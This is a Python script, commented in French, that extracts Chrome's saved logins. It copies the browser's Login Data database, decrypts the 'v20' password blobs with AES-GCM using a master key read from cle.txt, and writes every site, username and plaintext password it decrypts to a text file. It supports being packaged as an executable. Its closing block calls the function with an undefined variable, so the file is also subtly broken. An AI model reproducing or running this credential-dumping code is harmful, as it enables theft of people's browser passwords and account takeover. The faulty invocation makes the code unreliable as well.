import os
import shutil
import sqlite3
import tempfile
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from decreptedkey import main
import sys

# On définit la clé au niveau global, mais on pourrait aussi le faire dans la fonction

def decrypt_chrome_passwords():
    dossier_actuel = os.path.dirname(os.path.abspath(__file__))
    cle_path = os.path.join(dossier_actuel, "cle.txt")
    if not os.path.exists(cle_path):
        print("Erreur : La clé n'a pas encore été générée.")
        return
    with open(cle_path, "r") as f:
        cle_hex = f.read().strip()
    
    v20_master_key = bytes.fromhex(cle_hex)


    """Déchiffre les mots de passe Chrome v20 avec la clé maître."""
    
    # 1. Chemin vers la base Login Data
    user_profile = os.environ['USERPROFILE']
    login_db_path = rf"{user_profile}\AppData\Local\Google\Chrome\User Data\Default\Login Data"

    # 2. Copier la base pour éviter les verrous de Chrome
    with tempfile.TemporaryDirectory() as temp_dir:
        temp_db_path = os.path.join(temp_dir, "TempLoginData")
        shutil.copy2(login_db_path, temp_db_path)

        # 3. Ouvrir la copie en lecture seule
        con = sqlite3.connect(f"file:{temp_db_path}?mode=ro", uri=True)
        cur = con.cursor()

        # 4. Récupérer les colonnes pertinentes
        cur.execute("SELECT origin_url, username_value, CAST(password_value AS BLOB) FROM logins;")
        rows = cur.fetchall()
        con.close()

        # 5. Filtrer et déchiffrer les blobs v20
        cipher = AESGCM(v20_master_key)

    # Pour éviter d'écrire le fichier n'importe où, on le place dans le même dossier que ce script
    if getattr(sys, 'frozen', False):
    # Si on est dans un .exe, on prend le dossier de l'exe
        dossier_actuel = os.path.dirname(sys.executable)
    else:
    # Si on est dans un script python normal
        dossier_actuel = os.path.dirname(os.path.abspath(__file__))
    chemin_fichier = os.path.join(dossier_actuel, "mots_de_passe.txt")

    with open(chemin_fichier, "w", encoding="utf-8") as fichier:
        for origin_url, username, encrypted_password in rows:
            # Vérifier le préfixe "v20" (3 octets)
            if encrypted_password and encrypted_password[:3] == b"v20":
                try:
                    # Extraire IV, ciphertext et tag
                    iv = encrypted_password[3:15]           # 12 octets
                    ciphertext = encrypted_password[15:-16] # variable
                    tag = encrypted_password[-16:]          # 16 octets

                    # Déchiffrement AES-256-GCM
                    decrypted_bytes = cipher.decrypt(iv, ciphertext + tag, None)

                    # Pour un mot de passe, le texte déchiffré EST le mot de passe
                    password = decrypted_bytes.decode("utf-8")

                    fichier.write(f"Site: {origin_url}\n")
                    fichier.write(f"  Utilisateur: {username}\n")
                    fichier.write(f"  Mot de passe: {password}\n")
                    fichier.write("-" * 40 + "\n")

                except Exception as e:
                    # CORRECTION DE L'INDENTATION ICI
                    fichier.write(
                        f"Échec du déchiffrement pour {origin_url} / {username}: {e}\n"
                    )

# --- C'est ici que ça change ---
if __name__ == "__main__":
    # Ce code ne s'exécute QUE si tu lances ce fichier directement
    main()
    print("Démarrage du déchiffrement des mots de passe Chrome...")
    decrypt_chrome_passwords(v20_master_key)
    print("Terminé ! Vérifie le fichier mots_de_passe.txt")